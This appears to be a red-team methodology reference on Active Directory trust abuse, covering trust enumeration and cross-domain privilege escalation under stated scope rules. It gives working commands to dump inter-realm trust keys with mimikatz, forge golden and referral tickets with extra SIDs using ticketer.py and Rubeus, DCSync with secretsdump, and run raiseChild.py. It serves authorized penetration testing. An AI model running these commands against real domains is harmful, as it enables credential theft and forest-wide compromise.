
# AD Trusts — Cross-Domain & Cross-Forest Trust Abuse

Scope/ROE and severity caveats: see `ad-methodology`. File-specific: crossing a
trust means touching a second domain/forest that may be out of scope — before
authenticating to or forging a ticket/SAML token for a trusting/trusted domain,
confirm it's explicitly in-scope. Enumerating the trust (reading TDO attributes
from the compromised side) is normally safe; footholding the other domain needs sign-off.

Exec/job paths for alias-only tools and the operator-provisioned tag: `references/tooling.md` § Exec-safe tool invocations.

## Scope

- **Enumeration** — nltest, PowerShell GetAllTrustRelationships, netdom, PowerView Get-DomainTrust/Get-ForestTrust, ldeep/ldapdomaindump/ldapsearch-ad, netexec enum_trusts, BloodHound, TDO attribute analysis (transitivity/SID filtering/auth level/TGT delegation).
- **Inter-realm ticket abuse** — referral-ticket + golden-ticket forging with extra SIDs (mimikatz kerberos::golden, Impacket ticketer.py/getST.py/getftST.py, Rubeus golden/asktgs).
- **SID hijacking / SID history** — child-to-parent + inter-forest privesc via extra-SID injection (Enterprise Admins RID 519).
- **One-way trust** — TDO trust-key extraction (mimikatz lsadump::trust or tdo_dump) to reverse the effective direction.
- **SID-filtering bypass** — local-domain SID spoofing against the TDO authorized-SID list + keys-container/DNS/GPO/GoldenGMSA/schema-based families.
- **Trust creation** — a forest trust built from `Incoming Forest Trust Builders`/`Account Operators`.
- **Delegation / PAM / ADFS** — unconstrained delegation across trusts (TGT delegation + coercion); PAM/MIM (Shadow Security Principals, Bastion/Red Forest); ADFS/federation (DKM master-key extraction, Golden SAML via ADFSDump/ADFSpoof/WhiskeySAML/shimit).

## Trust enumeration

SID filtering, transitivity, TGT delegation, and authentication level vary per trust. Every
trust has a **TDO (Trusted Domain Object)** on each side, and the two sides can differ — check
both ends.

**Trust flavors**: Parent-Child and Tree-Root (automatic, intra-forest,
transitive, two-way), Shortcut/cross-link (manual, intra-forest), Forest and
External (manual, inter-forest — Forest trusts are transitive, External are
not), Realm (to a non-Windows Kerberos realm).

**Key TDO-derived characteristics to pull for every trust found:**

| Characteristic | Where it lives |
|---|---|
| Trust partner / direction | `trustPartner`, `trustDirection` |
| Transitivity | `trustAttributes` flags (`NON_TRANSITIVE`, `WITHIN_FOREST`, `FOREST_TRANSITIVE`) |
| SID filtering | `trustAttributes` (`QUARANTINED_DOMAIN` = full filtering; `TREAT_AS_EXTERNAL` = relaxed) + trust type — disabled by default intra-forest, enabled inter-forest |
| Authentication level | `trustAttributes` (`WITHIN_FOREST` → forest-wide; `CROSS_ORGANIZATION` → selective; inter-forest transitive → forest-wide; otherwise domain-wide) |
| TGT delegation | `trustAttributes` (`CROSS_ORGANIZATION_NO_TGT_DELEGATION` disables it; `WITHIN_FOREST` or `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION` enables it) |

```bash
# nltest (native)
nltest /trusted_domains

# PowerShell
([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()

# netexec / nxc
nxc ldap <DC_IP> -u <USER> -p <PASS> -M enum_trusts

# ldeep / ldapdomaindump / ldapsearch-ad (see references/recon.md for full LDAP-enum options)
ldeep ldap -u "$USER" -p "$PASSWORD" -d "$DOMAIN" -s ldap://"$DC_IP" trusts
/opt/tools/ldapsearch-ad/venv/bin/python3 /opt/tools/ldapsearch-ad/ldapsearch-ad.py --server "$DC_HOST" --domain "$DOMAIN" --username "$USER" --password "$PASSWORD" --type trusts
```

```powershell
# netdom, from a domain-joined host
netdom trust /domain:$DOMAIN

# PowerView
Get-DomainTrust                       # trusts for current user's domain
Get-ForestTrust                       # trusts for the current forest
Get-DomainForeignUser                 # users in groups outside their own domain
Get-DomainForeignGroupMember          # group members from a foreign domain
Get-DomainTrustMapping                # relational map of all reachable trusts
Get-DomainTrust -SearchBase "GC://$($ENV:USERDNSDOMAIN)"   # via Global Catalog — fast, one round trip to the PDC

# AD module
Get-ADTrust -Filter *
```

Beyond the trust object, enumerate what trusted principals can *do* on trusting resources
(groups, DACLs, delegation flags) — a trust alone grants no access. (BloodHound renders trusts
visually; collection: `references/recon-bloodhound.md`.) Read the raw `trustAttributes` on both sides:
do not rely on `Get-ADTrust` for TGT delegation.

## Building a trust from a delegated group

**Assumption:** only Enterprise or Domain Admins create trusts, and a forest trust cannot
hand over TGTs. In a forest root, `Incoming Forest Trust Builders` may create inbound forest trusts,
and neither it nor `DnsAdmins` is protected by AdminSDHolder, so `Account Operators` can add members
to both. A trust created over RPC can carry the TGT-delegation flag (`trustAttributes` 2056:
forest-transitive plus `0x800`). With a DNS conditional forwarder to a domain you control, a coerced
target DC then authenticates to you over Kerberos and delivers its TGT, which is DCSync.

**Signal:** the account you hold is in `Account Operators` or either of those groups, or controls
it. **Test** (read-only): the three groups' members (LDAP), and which trusts already exist. **Proof:**
needs a new trusted-domain object in the client's forest, a domain you run and a coercion: a
`state-change` with written approval, so normally report the chain of rights. **Not it:** an
ordinary trust creation, or a default cross-forest trust, which has TGT delegation off.

## Inter-realm ticket abuse

Kerberos across a trust relies on an **inter-realm key** (a shared secret rotated roughly every
30 days; parent-child pairs share one implicitly). Two forgery options:

1. **Referral ticket** (inter-realm TGT) — forged with the inter-realm key;
   still requires a service-ticket request against the target realm's KDC
   afterward.
2. **Golden ticket** — forged with the compromised domain's krbtgt hash; the
   target DC handles service-ticket issuance itself. Useful when an org has
   rolled krbtgt but the inter-realm key is unknown, or vice versa.

Both can carry an **extra SID** (SID history) in the forged ticket, subject
to whatever SID filtering the trust enforces (`references/trusts-sid.md` § SID hijacking / SID history abuse).

```powershell
# Dump the inter-realm keys (look for TRUST_NAME$ entries, [In]/[Out] sections)
mimikatz.exe "lsadump::trust /patch" "exit"
# Only rc4_hmac_nt (the trust account NT hash) is usable to request a TGT for
# the trust account; the aes256_hmac/aes128_hmac values shown are inter-realm
# derivations, not directly usable the same way.
```

*Applicability*: this RC4-only trust-account TGT path also depends on RC4 still being
allowed for the trust account. Check the trust object's/DC's encryption-type
configuration and the DC patch level (RC4 default deprecation, see
`references/credential-access.md`) before relying on it; a failure there is an
environment result, not a tool failure.

**Golden ticket, cross-trust:**

```bash
# Impacket
ticketer.py -nthash "<krbtgt_NT_hash>" -domain-sid "<compromised_domain_SID>" \
  -domain "<compromised_domain_FQDN>" -extra-sid "<target_domain_SID>-<RID>" "someusername"
KRB5CCNAME="someusername.ccache" secretsdump.py -k -no-pass "<compromised_domain_FQDN>/someusername@<dc>"

# raiseChild.py automates this end-to-end when SID filtering is disabled
raiseChild.py "compromised_domain"/"compromised_domain_admin":"$PASSWORD"
```

```powershell
Rubeus.exe golden /user:Administrator /domain:<compromised_domain_FQDN> /sid:<compromised_domain_SID> `
  /sids:<target_domain_SID>-<RID> /krbtgt:<krbtgt_NT_hash> /ptt
```

**Referral ticket, cross-trust** (needs the inter-realm key, not krbtgt):

```bash
ticketer.py -nthash "<inter-realm_key>" -domain-sid "<compromised_domain_SID>" \
  -domain "<compromised_domain_FQDN>" -extra-sid "<target_domain_SID>-<RID>" \
  -spn "krbtgt/<target_domain_fqdn>" "someusername"
KRB5CCNAME="someusername.ccache" getST.py -k -no-pass -spn "CIFS/<dc>" "<target_domain_fqdn>/someusername@<target_domain_fqdn>"
```

```powershell
.\asktgs.exe c:\temp\trust.kirbi CIFS/machine.domain.local
Rubeus.exe asktgs /ticket:c:\ad\tools\mcorp-ticket.kirbi /service:LDAP/mcorp-dc.moneycorp.local /dc:mcorp-dc.moneycorp.local /ptt
kirbikator lsa .\ticket.kirbi    # kekeo's kirbikator: not in the image — operator-provisioned
```

**Technique-to-relationship matrix** (requires Domain Admin-equivalent
access to the source domain in every row):

| Source | Target | Technique | Trust relationship |
|---|---|---|---|
| Root | Child | Golden ticket + Enterprise Admins extra-sid | Intra-forest (two-way) |
| Child | Child | SID history / extra-sid | Intra-forest parent-child (two-way) |
| Child | Root | SID history / extra-sid | Intra-forest tree-root (two-way) |
| Forest A | Forest B | Coercion + unconstrained delegation (`references/trusts-pam-federation.md` § Unconstrained delegation abuse across trusts) | Inter-forest / external |
